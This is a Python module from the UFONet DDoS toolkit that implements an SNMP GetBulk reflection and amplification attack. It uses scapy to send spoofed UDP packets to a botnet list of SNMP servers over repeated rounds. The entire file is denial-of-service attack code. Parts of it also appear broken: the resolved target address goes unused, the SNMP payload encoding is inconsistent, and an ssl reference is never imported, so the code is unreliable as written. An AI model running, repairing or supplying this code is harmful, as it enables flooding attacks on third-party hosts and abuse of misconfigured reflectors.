#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random, socket
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

snmp_file = "botnet/snmp.txt" # SNMP servers IP list
ttl = 128

# UFONet SNMP GetBulk Amplification (GETBULK)
# A GetBulk-Request (PDU type 0xA5) walks the whole MIB subtree in one round
# trip, so a UDP/161 reflector answers with a far bigger payload than a plain
# Get ever produces -- the amplification of SNIPER, multiplied.

def randIP():
    return ".".join(map(str, (random.randint(0, 255) for _ in range(4))))

def _getbulk_payload():
    # minimal SNMPv2c GetBulk-Request: version=1, community="public",
    # request-id 0, max-repetitions 25, error-index 0, one empty-ish varbind
    oid = bytes.fromhex("06012b06010201010100")  # 1.3.6.1.2.1.1.1.0
    varbind = bytes([0x30, len(oid) + 2, 0x06, len(oid)]) + oid + bytes([0x05, 0x00])
    body = (bytes.fromhex("02010204") + b"public" +      # version + community
            bytes([0xa5, 0x20]) +                          # GetBulk-Request
            bytes.fromhex("020100") +                      # request-id 0
            bytes.fromhex("02020019") +                    # max-repetitions 25
            bytes.fromhex("02020000") +                    # error-index 0
            varbind)
    return body

def getbulkize(target, rounds):
    port = 161
    if target.startswith('http://'):
        target = target.replace('http://', '')
    elif target.startswith('https://'):
        target = target.replace('https://', '')
    if ':' in target and not target.count(':') > 1:
        host_part, port_part = target.rsplit(':', 1)
        if port_part.isdigit():
            target = host_part
            port = int(port_part)
    try:
        ip = socket.gethostbyname(target)
    except (OSError, socket.error):
        try:
            import dns.resolver
            from core._dns_pool import random_resolvers
            r = dns.resolver.Resolver()
            r.nameservers = random_resolvers(2)
            for a in r.resolve(target, "A"):
                ip = str(a)
                break
        except Exception:
            ip = target
    n = 0
    try:
        from core._botnet import roster_for
        snmp_d, _usable = roster_for("GETBULK", snmp_file, kind="snmp")
        if not _usable: # a missing file used to crash the thread
            return
        for x in range(0, int(rounds)):
            try:
                n = n + 1
                print("[Info] [AI] [GETBULK] Shooting 'magnetar' ["+str(n)+"] -> [REFLECTING!]")
                for j in snmp_d:
                    src_ip = randIP()
                    packet = IP(src=src_ip, dst=j, ttl=ttl)
                    packet = packet / UDP(sport=RandShort(), dport=port) / _getbulk_payload()
                    try:
                        send(packet, verbose=0)
                        print("[Info] [AI] [GETBULK] Bulk sent to ["+str(j)+"] -> [AMPLIFYING!]")
                    except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                        print("[Error] [AI] [GETBULK] Bulk FAILED to ["+str(j)+"] -> [PASSING!]")
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [GETBULK] Failed to engage with 'magnetar' ["+str(n)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [GETBULK] Failing to engage... -> Is still target online? -> [Checking!]")

class GETBULK(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] SNMP GetBulk Amplification (GETBULK) is ready to fire: [" , rounds, "shots ]")
        getbulkize(target, rounds)